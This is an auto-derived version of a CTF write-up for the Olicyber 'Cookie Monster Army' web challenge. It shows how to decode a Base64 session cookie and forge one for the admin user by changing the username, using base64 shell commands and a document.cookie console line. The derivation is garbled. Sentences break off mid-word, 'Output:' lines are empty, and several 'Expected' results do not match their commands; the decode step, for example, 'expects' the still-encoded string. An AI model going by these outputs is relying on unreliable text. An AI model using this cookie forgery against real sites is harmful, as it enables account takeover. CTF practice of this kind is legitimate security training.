# Cookie Monster Army

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6A6FB6071F599AF7`
> Repository: AnouarVision/ctf-writeups
> Original path: Olicyber/OIC/Web Security/06 - CookieMonsterArmy/writeup-en.md
> Source: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/06%20-%20CookieMonsterArmy/writeup-en.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Cookie Monster is tired of this bitter world, but to conquer it he'll need all the help he can get. Enlist yourself for this mission too!*

## Concept

By inspecting the cookies through your browser's developer tools (F12 → Application/Storage → Cookies) or a proxy like Burp Suite, you notice a session cookie with a suspicious value: The format suggests Base64 encoding. Decoding it from the terminal: Output:

## Objective

Reproduce the documented solution for Cookie Monster Army and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 1 — Initial Reconnaissance
- Step 2 — Session Cookie Analysis
- Step 2 — Session Cookie Analysis (command 2)
- Step 5 — Exploit

## Tools

burpsuite

## Phases

### recon: Step 1 — Initial Reconnaissance

When visiting the site, you are greeted with a registration and login page. After creating an account and authenticating, you are redirected to:

**Expected:** http://cma.challs.olicyber.it/home.php

### analysis: Step 2 — Session Cookie Analysis

By inspecting the cookies through your browser's developer tools (F12 → Application/Storage → Cookies) or a proxy like Burp Suite, you notice a session cookie with a suspicious value: The format suggests Base64 encoding. Decoding it from the terminal: Output:

```bash
echo "MjAyNi8wMy8xMS0xNzczMjQ2NzQ4LWhhY2tlcmZyZWdz" | base64 -d
```

**Expected:** MjAyNi8wMy8xMS0xNzczMjQ2NzQ4LWhhY2tlcmZyZWdz

### analysis: Step 2 — Session Cookie Analysis (command 2)

By inspecting the cookies through your browser's developer tools (F12 → Application/Storage → Cookies) or a proxy like Burp Suite, you notice a session cookie with a suspicious value: The format suggests Base64 encoding. Decoding it from the terminal: Output:

Documented artifact:
2026/03/11-1773246748-

**Expected:** MjAyNi8wMy8xMS0xNzczMjQ2NzQ4LWhhY2tlcmZyZWdz

### exploitation: Step 5 — Exploit

The objective is to impersonate the admin user. Simply: 1. Build the modified payload, keeping the same date and timestamp but changing the username: 2. Encode it in Base64: Output: 3. Replace the cookie value in your browser: Open DevTools (F12 → Application → Cookies) Find the session cookie Modify its value with the new encoded payload Or use the browser console: document.cookie = "session=MjAyNi8wMy8xMS0xNzczMjQ2NzQ4LWFkbWlu; path=/"; 4. Reload the page — you are now authenticated as admin a

```bash
echo -n "2026/03/11-1773246748-admin" | base64
```

**Expected:** 2026/03/11-1773246748-admin
...
MjAyNi8wMy8xMS0xNzczMjQ2NzQ4LWFkbWlu

## Source

- Repository: `AnouarVision/ctf-writeups`
- Path: `Olicyber/OIC/Web Security/06 - CookieMonsterArmy/writeup-en.md`
- Commit: `dff6609cbff33e8f116a5157790641860c4357a0`
- URL: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/06%20-%20CookieMonsterArmy/writeup-en.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
